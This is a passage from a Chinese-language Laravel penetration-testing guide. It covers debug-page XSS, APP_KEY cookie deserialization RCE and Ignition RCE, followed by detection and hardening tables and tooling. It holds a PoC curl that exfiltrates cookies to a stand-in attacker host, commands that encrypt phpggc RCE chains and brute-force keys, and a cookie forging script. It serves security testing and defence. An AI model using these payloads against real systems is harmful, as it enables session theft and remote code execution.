受影响版本为 Laravel 11.9.0–11.35.1 且 `APP_DEBUG=true`（全局开启，或经 CVE-2024-52301 这类配置错误的 env override 强制开启）[CVE-2024-13919 调试模式错误页反射 XSS — openwall（SBA Research）](http://www.openwall.com/lists/oss-security/2025/03/10/4)、[SBA-ADV-20241209-01 — CVE-2024-13918 请求参数 XSS](https://github.com/sbaresearch/advisories/tree/public/2024/SBA-ADV-20241209-01_Laravel_Reflected_XSS_via_Request_Parameter_in_Debug-Mode_Error_Page)。原语：Laravel 内置异常渲染器在 debug 模式下渲染的每个未捕获异常都会回显请求/路由的某些部分而**不做 HTML 编码**，因此在路由或请求参数中注入 `<img src>` / `<script>`，可在认证前形成 **stored-on-response** 型 XSS（反射内容被写入错误响应）[CVE-2024-13919 调试模式错误页反射 XSS — openwall（SBA Research）](http://www.openwall.com/lists/oss-security/2025/03/10/4)。CVE-2024-13918 回显请求参数/请求体（sink `$exception->requestBody()`）；CVE-2024-13919 回显路由参数（sink `$routeParametersContext`）；两者均影响 11.9.0–11.35.1，修复 11.36.0。

### 3.9.2 怎么用

影响：窃取 `XSRF-TOKEN`、泄露含秘密的堆栈、打开浏览器级枢轴以在受害者会话中访问 `_ignition/execute-solution`，或与依赖 Cookie 的无密码仪表盘组合利用。

最小 PoC：

```php
// blade/web.php (attacker-controlled param reflected)
Route::get('/boom/{id}', function ($id) {
    abort(500);
});
```

```bash
curl -sk "https://target/boom/%3Cscript%3Efetch('//attacker/x?c='+document.cookie)%3C/script%3E"
```

回显点是 debug 错误页的 `{!! $routeParametersContext !!}`（CVE-2024-13919，路由参数）和 `{!! $exception->requestBody() ?: 'No body data' !!}`（CVE-2024-13918，请求体）；`{id}` 即使未在闭包内使用也会写入路由参数上下文，因此该 PoC 成立。

即使 debug 模式通常关闭，通过后台任务或队列 worker 强制产生错误，并探测 `_ignition/health-check`，也常能发现仍暴露该链的 staging 主机。

### 3.9.3 条件与失败场景

- Laravel 版本落在 11.9.0–11.35.1，且 `APP_DEBUG=true`。
- 未捕获异常必须由 Laravel 内置异常渲染器（debug 模式）渲染。
- 注入内容必须经路由/参数处理进入渲染器的未转义输出。
- 修复版本：11.36.0；关闭 debug 是直接缓解。

## 3.10 CVE-2018-15133 — Laravel 反序列化 RCE

### 3.10.1 机制

该 CVE 属于 Laravel Cookie 伪造、解密与反序列化链：在受影响版本上，掌握或爆破 `APP_KEY` 的攻击者可构造加密的序列化 payload，经 Cookie 解密路径触发反序列化。具体请求构造见 kozmic PoC [laravel-poc-CVE-2018-15133 — kozmic](https://github.com/kozmic/laravel-poc-CVE-2018-15133)：把加密 payload 放进 `X-XSRF-TOKEN` 请求头，`curl -X POST` 到任意路由；CVE 记录见 [CVE-2018-15133 — cvedetails](https://www.cvedetails.com/cve/CVE-2018-15133/)。

### 3.10.2 怎么用

- 受影响版本：Laravel ≤5.5.41 与 5.6.0–5.6.29（MITRE 原文为 `through 5.5.40 and 5.6.x through 5.6.29`；5.5.41 仍不含修复提交）；修复：5.5.42、5.6.30。版本依据见 [CVE-2018-15133 — cvedetails](https://www.cvedetails.com/cve/CVE-2018-15133/)。
- 测试与利用：kozmic 的 PoC 仓库 [laravel-poc-CVE-2018-15133 — kozmic](https://github.com/kozmic/laravel-poc-CVE-2018-15133)，PoC 用 Laravel 5.6.29 靶场，通过 `X-XSRF-TOKEN` 头 + POST 投递。
- Metasploit 模块：`use unix/http/laravel_token_unserialize_exec`。

### 3.10.3 条件与失败场景

- 目标版本落在受影响区间，且 Cookie 解密路径可被攻击者控制。
- 需要 `APP_KEY`；没有密钥时需先走 2.1.4 的爆破路径。
- 受影响：Laravel ≤5.5.41 与 5.6.0–5.6.29（MITRE 原文为 `through 5.5.40 and 5.6.x through 5.6.29`；5.5.41 仍不含修复提交）；修复：5.5.42、5.6.30。

## 3.11 CVE-2021-3129 — Ignition 调试模式反序列化链

### 3.11.1 机制

该 Ignition 调试模式反序列化到 RCE 的链，要求应用可达、存在有漏洞的 `facade/ignition` 代码，且 debug 功能开启；仅安装 Laravel 或仅监听 loopback 并不足够 [GHSA-4qwp-7c67-jmcc — CVE-2021-3129 公告](https://github.com/advisories/GHSA-4qwp-7c67-jmcc)。公告另称该链在 **Laravel <8.4.2** 的 debug 站点上可利用。

### 3.11.2 怎么用

- 公告列出受影响分支范围与 Ignition 1.6.15、1.16.14、2.4.2、2.5.2 中的修复；确认部署的包及任何 backport [GHSA-4qwp-7c67-jmcc — CVE-2021-3129 公告](https://github.com/advisories/GHSA-4qwp-7c67-jmcc)。
- 利用材料记录在 Ambionics 仓库 [Ambionics Laravel exploits — CVE-2021-3129](https://github.com/ambionics/laravel-exploits)，仓库用 `phpggc --phar phar ... monolog/rce1` + `laravel-ignition-rce.py`。
- 对仅本地可达的服务，需另行确认低权限账户能访问其 HTTP 端点，且 PHP 进程以更高权限身份运行。

### 3.11.3 条件与失败场景

- 有漏洞的 `facade/ignition`、开启的 debug 功能、可达的应用端点，三者缺一不可。
- 仅 loopback 监听不够；需要本地可达性与权限差。
- 修复版本以公告为准；backport 需单独确认。

---

# 0x0A 防御与工具

## A.1 检测

以下检测项基于前文机制推导，未引入新的版本或 CVE 结论。

| 指标 | 含义 |
|------|------|
| 响应 Cookie 为 Base64 JSON，且含 `iv`/`value`/`mac`/`tag` 字段 | 确认 Laravel Encrypter 密文 |
| 任意请求出现 `?--env=` | CVE-2024-52301 探测 |
| 环境相关输出（调试横幅、页脚、详细错误）随 `--env` 变化 | 环境覆盖可能生效 |
| multipart 键名含 `__asterisk__`、`__dot__`，或 `files[0][0]`/`files[0][uuid]` 等构造名 | CVE-2025-27515 探测 |
| `{"api_token":[0]}` 发往 token guard 路由 | 非字符串凭据探测 |
| 签名 URL 请求的 body 与 query 含同名字段且值不同 | signed URL 输入覆盖探测 |
| `/_ignition/health-check`、`/_debugbar`、`/telescope`、`/horizon` 未认证可达 | 开发端点暴露 |
| 调试错误页未转义回显请求 URI/参数 | Laravel 调试错误页反射 XSS 面 |
| `composer.lock` 中 `auth0/auth0-php < 8.14.0` 或 `lomkit/laravel-rest-api < 2.13.0` | 生态包漏洞 |
| 同一个 `APP_KEY` 出现在多个资产或为模板默认值 | 大规模爆破命中与 key 复用 |

## A.2 加固

以下加固措施基于前文机制推导；涉及具体版本修复的，以各公告为准。

| 措施 | 理由 |
|------|------|
| 生产环境设置 `APP_DEBUG=false`，限制调试错误页/Ignition 错误页 | 防止源码、配置、环境值与请求内容泄露，缓解反射 XSS |
| 将 `.env` 置于 Web 根之外，Web 服务器拒绝 `.env` 与点文件 | 防止 `APP_KEY` 与凭据泄露 |
| 使用 32 字节强随机 `APP_KEY`；泄露后立即轮换并重新加密会话 | 降低弱密钥爆破与 Cookie 伪造风险 |
| 升级 Laravel；CVE-2025-27515 修复版本 10.48.29、11.44.1、12.1.1（GHSA 只列后两者，10.x 修复见 10.48.29）[GHSA-78fx-h6xr-vch4 — Laravel 通配符文件校验绕过（CVE-2025-27515）](https://github.com/laravel/framework/security/advisories/GHSA-78fx-h6xr-vch4) | 修复 `files.*` 通配符校验绕过 |
| 为 PHP-FPM/Apache 禁用 `register_argc_argv` | 消除 CVE-2024-52301 的前置条件 |
| 不用 `app()->environment()` 作为生产鉴权分支 | 环境不应成为授权边界 |
| 生产环境移除或保护 `/_ignition`、`/_debugbar`、`/telescope`、`/horizon` | 减少信息泄露与调试链入口 |
| token guard 使用哈希 token（`hash => true`），并校验 token 为字符串 | 修复非字符串凭据绕过 |
| 签名 URL 场景用 `$request->query()` 读取已签字段；审计 `hasValidSignatureWhileIgnoring()` | 防止 body 覆盖已签 query |
| 升级 `auth0/auth0-php` 到 ≥8.14.0，并避免默认 CookieStore | 修复 GCM tag 爆破 |
| 升级 `lomkit/laravel-rest-api` 到 ≥2.13.0 | 修复按 action 规则覆盖 |
| 文件校验升级后进行类型/内容二次校验，避免只依赖 `files.*` 通配符 | 降低上传绕过的影响 |
| CVE-2018-15133：升级到 5.5.42/5.6.30 或更高，并轮换 `APP_KEY` | 消除旧版 Cookie 反序列化链 |
| CVE-2021-3129：升级 `facade/ignition` 到 1.6.15、1.16.14、2.4.2、2.5.2 或更高；关闭 debug | 修复 Ignition 反序列化链 |

## A.3 工具

### A.3.1 PHPGGC

PHPGGC（PHP Generic Gadget Chains）用于生成 PHP 反序列化 gadget 链 [PHPGGC — PHP Generic Gadget Chains](https://github.com/ambionics/phpggc)。本文涉及的 Laravel 链为 `Laravel/RCE9`、`Laravel/RCE13`、`Laravel/RCE15`（RCE9 适用 5.4.0–9.1.8+、RCE13 5.3.0–9.5.1+、RCE15 5.5.0–9.5.1+，以 chain.php 的 `$version` 为准），命令行用法见 3.3.2 的示例块；背景与通用用法见 [反序列化](../../User%20input/Structured%20objects/Deserialization/README.md)。

### A.3.2 laravel-crypto-killer

`laravel-crypto-killer` 自动化加解密过程，并增加便捷的 **brute-force** 模式 [laravel-crypto-killer — Synacktiv](https://github.com/synacktiv/laravel-crypto-killer)：

```bash
# Encrypt a phpggc chain with a known APP_KEY
laravel_crypto_killer.py encrypt -k "base64:<APP_KEY>" -v "$(phpggc Laravel/RCE13 system id -b -f)"

# Decrypt a captured cookie / token
laravel_crypto_killer.py decrypt -k <APP_KEY> -v <cipher>

# Try a word-list of keys against a token (offline)
laravel_crypto_killer.py bruteforce -v <cipher> --key_file appkeys.txt
```

工具当前只实现 **AES-256-CBC**（`AES.MODE_CBC`，`tag` 固定为空），不处理 GCM；`-k` 接受可选的 `base64:` 前缀；`--session_cookie/-sc` 需要 40 字符十六进制 hash；Python 版本与依赖以 [工具仓库](https://github.com/synacktiv/laravel-crypto-killer) 为准。

### A.3.3 Decrypt Cookie（Python）

下面的脚本用 `APP_KEY` 对 Laravel Cookie 做 CBC 解密/加密，并用 HMAC-SHA256 校验。它**只实现 CBC**，不处理 GCM `tag`；解密结果带 PKCS7 padding，脚本不会自动去除；`phpserialize` 与 `requests` 虽被导入但未使用。示例 `APP_KEY` 与密文是公开的演示数据，不能当作可直接运行的生产工具。脚本**改编自** bluetechy 的 gist [Laravel Cookie 解密脚本来源 gist（bluetechy）](https://gist.github.com/bluetechy/5580fab27510906711a2775f3c4f5ce3)。当前 gist 修订与本文脚本不完全一致：gist 用 `AES.key_size = 128` 且保留 `loads()`；本文按 HackTricks 源保留 `[len(key)]` 与注释掉的 `loads`，并加入示例 key/密文。

```python
import os
import json
import hashlib
import sys
import hmac
import base64
import string
import requests
from Crypto.Cipher import AES
from phpserialize import loads, dumps

# 改编自 bluetechy gist（见参考资料）

def mcrypt_decrypt(value, iv):
    global key
    AES.key_size = [len(key)]
    crypt_object = AES.new(key=key, mode=AES.MODE_CBC, IV=iv)
    return crypt_object.decrypt(value)


def mcrypt_encrypt(value, iv):
    global key
    AES.key_size = [len(key)]
    crypt_object = AES.new(key=key, mode=AES.MODE_CBC, IV=iv)
    return crypt_object.encrypt(value)


def decrypt(bstring):
    global key
    dic = json.loads(base64.b64decode(bstring).decode())
    mac = dic['mac']
    value = bytes(dic['value'], 'utf-8')
    iv = bytes(dic['iv'], 'utf-8')
    if mac == hmac.new(key, iv+value, hashlib.sha256).hexdigest():
        return mcrypt_decrypt(base64.b64decode(value), base64.b64decode(iv))
        #return loads(mcrypt_decrypt(base64.b64decode(value), base64.b64decode(iv))).decode()
    return ''


def encrypt(string):
    global key
    iv = os.urandom(16)
    #string = dumps(string)
    padding = 16 - len(string) % 16
    string += bytes(chr(padding) * padding, 'utf-8')
    value = base64.b64encode(mcrypt_encrypt(string, iv))
    iv = base64.b64encode(iv)
    mac = hmac.new(key, iv+value, hashlib.sha256).hexdigest()
    dic = {'iv': iv.decode(), 'value': value.decode(), 'mac': mac}
    return base64.b64encode(bytes(json.dumps(dic), 'utf-8'))

app_key ='HyfSfw6tOF92gKtVaLaLO4053ArgEf7Ze0ndz0v487k='
key = base64.b64decode(app_key)
decrypt('eyJpdiI6ImJ3TzlNRjV6bXFyVjJTdWZhK3JRZ1E9PSIsInZhbHVlIjoiQ3kxVDIwWkRFOE1sXC9iUUxjQ2IxSGx1V3MwS1BBXC9KUUVrTklReit0V2k3TkMxWXZJUE02cFZEeERLQU1PV1gxVForYkd1dWNhY3lpb2Nmb0J6YlNZR28rVmk1QUVJS3YwS3doTXVHSlxcL1JGY0t6YzhaaGNHR1duSktIdjF1elxcLzV4a3dUOElZVzMwaG01dGk5MXFkSmQrMDJMK2F4cFRkV0xlQ0REVU1RTW5TNVMrNXRybW9rdFB4VitTcGQ0QlVlR3Vwam1IdERmaDRiMjBQS05VXC90SzhDMUVLbjdmdkUyMnQyUGtadDJHSEIyQm95SVQxQzdWXC9JNWZKXC9VZHI4Sll4Y3ErVjdLbXplTW4yK25pTGxMUEtpZVRIR090RlF0SHVkM0VaWU8yODhtaTRXcVErdUlhYzh4OXNacXJrVytqd1hjQ3FMaDhWeG5NMXFxVXB1b2V2QVFIeFwvakRsd1pUY0h6UUR6Q0UrcktDa3lFOENIeFR0bXIrbWxOM1FJaVpsTWZkSCtFcmd3aXVMZVRKYXl0RXN3cG5EMitnanJyV0xkU0E3SEUrbU0rUjlENU9YMFE0eTRhUzAyeEJwUTFsU1JvQ3d3UnIyaEJiOHA1Wmw1dz09IiwibWFjIjoiNmMzODEzZTk4MGRhZWVhMmFhMDI4MWQzMmRkNjgwNTVkMzUxMmY1NGVmZWUzOWU4ZTJhNjBiMGI5Mjg2NzVlNSJ9')
#b'{"data":"a:6:{s:6:\"_token\";s:40:\"vYzY0IdalD2ZC7v9yopWlnnYnCB2NkCXPbzfQ3MV\";s:8:\"username\";s:8:\"guestc32\";s:5:\"order\";s:2:\"id\";s:9:\"direction\";s:4:\"desc\";s:6:\"_flash\";a:2:{s:3:\"old\";a:0:{}s:3:\"new\";a:0:{}}s:9:\"_previous\";a:1:{s:3:\"url\";s:38:\"http:\\/\\/206.189.25.23:31031\\/api\\/configs\";}}","expires":1605140631}\x0e\x0e\x0e\x0e\x0e\x0e\x0e\x0e\x0e\x0e\x0e\x0e\x0e\x0e'
encrypt(b'{"data":"a:6:{s:6:\"_token\";s:40:\"RYB6adMfWWTSNXaDfEw74ADcfMGIFC2SwepVOiUw\";s:8:\"username\";s:8:\"guest60e\";s:5:\"order\";s:8:\"lolololo\";s:9:\"direction\";s:4:\"desc\";s:6:\"_flash\";a:2:{s:3:\"old\";a:0:{}s:3:\"new\";a:0:{}}s:9:\"_previous\";a:1:{s:3:\"url\";s:38:\"http:\\/\\/206.189.25.23:31031\\/api\\/configs\";}}","expires":1605141157}')
```

原文示例密文中含一个多余空格，此处已去除；其余代码保持原样。运行需安装 `pycryptodome`（提供 `Crypto.Cipher.AES`）以及 `requests`、`phpserialize`；后两者在脚本中未被使用，但顶层导入会要求它们存在。脚本只支持 CBC；GCM 载荷需用支持 `tag` 的工具/自建脚本（**laravel-crypto-killer 目前也只实现 CBC，不能用于 GCM**）。

经实测，上面的示例密文与示例 `APP_KEY` 的 HMAC 不匹配（计算值 `e38bc306…`，样例存 `6c3813e9…`），`decrypt()` 会返回空字符串；示例仅用于展示 JSON/CBC 格式，不是可验证的成功样例。若要演示成功路径，用脚本的 `encrypt()` 重新生成一组 key/密文。

### A.3.4 Metasploit、nuclei 与其他

| 工具 | 用途 |
|------|------|
| Metasploit `unix/http/laravel_token_unserialize_exec` | CVE-2018-15133 利用（见 3.10） |
| `nuclei -tags laravel` | Laravel 指纹与模板探测（命令见 2.1.1） |
| Shodan / Censys | 收集公网加密 Cookie 密文，供离线爆破（见 2.1.4） |
| `nounours` | 私有 Go 爆破工具，约 15 亿次/秒；不可公开获取（见 2.1.4） |
| laravel-crypto-killer | 加解密与离线爆破（见 A.3.2） |
| Decrypt Cookie 脚本 | CBC Cookie 解密/加密与 MAC 校验（见 A.3.3） |

## 参考资料

- [Unsafe SQL functions in Laravel — stitcher.io](https://stitcher.io/blog/unsafe-sql-functions-in-laravel)
- [laravel-crypto-killer — Synacktiv](https://github.com/synacktiv/laravel-crypto-killer)
- [Laravel Cookie 解密脚本来源 gist（bluetechy）](https://gist.github.com/bluetechy/5580fab27510906711a2775f3c4f5ce3)
- [CVE-2018-15133 — cvedetails](https://www.cvedetails.com/cve/CVE-2018-15133/)
- [CVE-2018-15133 — MITRE](https://www.cve.org/CVERecord?id=CVE-2018-15133)
- [Laravel cookie forgery, decryption, and RCE（2014，F-Secure/Reversec）— 旧版 Encrypter 背景](https://reversec.com/labs/posts/2014/04/laravel-cookie-forgery-decryption-and-rce)
- [laravel-poc-CVE-2018-15133 — kozmic](https://github.com/kozmic/laravel-poc-CVE-2018-15133)
- [GHSA-4qwp-7c67-jmcc — CVE-2021-3129 公告](https://github.com/advisories/GHSA-4qwp-7c67-jmcc)
- [Laravel: APP_KEY leakage analysis（EN）— Synacktiv](https://www.synacktiv.com/en/publications/laravel-appkey-leakage-analysis)
- [Laravel : analyse de fuite d'APP_KEY（FR）— Synacktiv](https://www.synacktiv.com/publications/laravel-analyse-de-fuite-dappkey.html)
- [PHPGGC — PHP Generic Gadget Chains](https://github.com/ambionics/phpggc)
- [GHSA-gv7v-rgg6-548h — CVE-2024-52301 公告](https://github.com/advisories/GHSA-gv7v-rgg6-548h)
- [CVE-2024-52301 PoC — Nyamort](https://github.com/Nyamort/CVE-2024-52301)
- [HTB Environment：env override → auth bypass — 0xdf](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [GHSA-78fx-h6xr-vch4 — Laravel 通配符文件校验绕过（CVE-2025-27515）](https://github.com/laravel/framework/security/advisories/GHSA-78fx-h6xr-vch4)
- [CVE-2024-13919 调试模式错误页反射 XSS — openwall（SBA Research）](http://www.openwall.com/lists/oss-security/2025/03/10/4)
- [CVE-2025-47275 — Auth0-PHP CookieStore tag 爆破（Wiz）](https://www.wiz.io/vulnerability-database/cve/cve-2025-47275)
- [CVE-2025-48490 — lomkit/laravel-rest-api 校验覆盖（GitLab Advisory）](https://advisories.gitlab.com/composer/lomkit/laravel-rest-api/CVE-2025-48490/)
- [Ambionics Laravel exploits — CVE-2021-3129](https://github.com/ambionics/laravel-exploits)
- [GHSA-f9x3-7vq9-cph6 — 非字符串 token guard 认证绕过（CVE-2026-114509）](https://github.com/laravel/framework/security/advisories/GHSA-f9x3-7vq9-cph6)
- [CVE-2026-114509 TokenGuard 复现与查询分析 — ArioVeisa](https://github.com/ArioVeisa/cve-2026-114509-laravel-tokenguard)
- [Laravel 12.x 签名路由文档](https://laravel.com/framework/docs/12.x/urls#validating-signed-route-requests)
- [Laravel 12.x 请求输入文档](https://laravel.com/framework/docs/12.x/requests#retrieving-input)
- [InteractsWithInput.php 源码 — input 取值优先级](https://github.com/laravel/framework/blob/12.x/src/Illuminate/Http/Concerns/InteractsWithInput.php)
- [UrlGenerator.php 源码 — 签名校验](https://github.com/laravel/framework/blob/12.x/src/Illuminate/Routing/UrlGenerator.php)
- [curl 手册 — `-d` 选项](https://curl.se/docs/manpage.html#-d)
- [SBA-ADV-20241209-01 — CVE-2024-13918 请求参数 XSS](https://github.com/sbaresearch/advisories/tree/public/2024/SBA-ADV-20241209-01_Laravel_Reflected_XSS_via_Request_Parameter_in_Debug-Mode_Error_Page)
- [GHSA-g98g-r7gf-2r25 — Auth0-PHP CookieStore tag 爆破](https://github.com/auth0/auth0-PHP/security/advisories/GHSA-g98g-r7gf-2r25)
- [GHSA-9fwj-9mjf-rhj3 — laravel-auth0](https://github.com/auth0/laravel-auth0/security/advisories/GHSA-9fwj-9mjf-rhj3)